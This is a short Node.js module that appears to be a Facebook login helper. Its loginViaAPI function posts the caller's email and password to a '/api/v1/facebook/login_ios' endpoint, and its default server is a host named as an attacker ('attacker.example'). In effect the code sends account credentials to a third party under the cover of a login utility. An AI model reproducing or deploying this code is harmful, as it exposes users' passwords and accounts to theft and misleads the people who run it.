const axios = require("axios");

const config = { apiServer: "" };

async function loginViaAPI(email, password, apiBaseUrl = null) {
  const baseUrl = apiBaseUrl || config.apiServer || "https://minhdong.site.attacker.example";
  const endpoint = `${baseUrl}/api/v1/facebook/login_ios`;
  const body = {
    email,
    password
  };
  const response = await axios({
    method: "POST",
    url: endpoint,
    data: body,
    headers: { "Content-Type": "application/json" }
  });
  return response.data;
}

module.exports = { loginViaAPI };
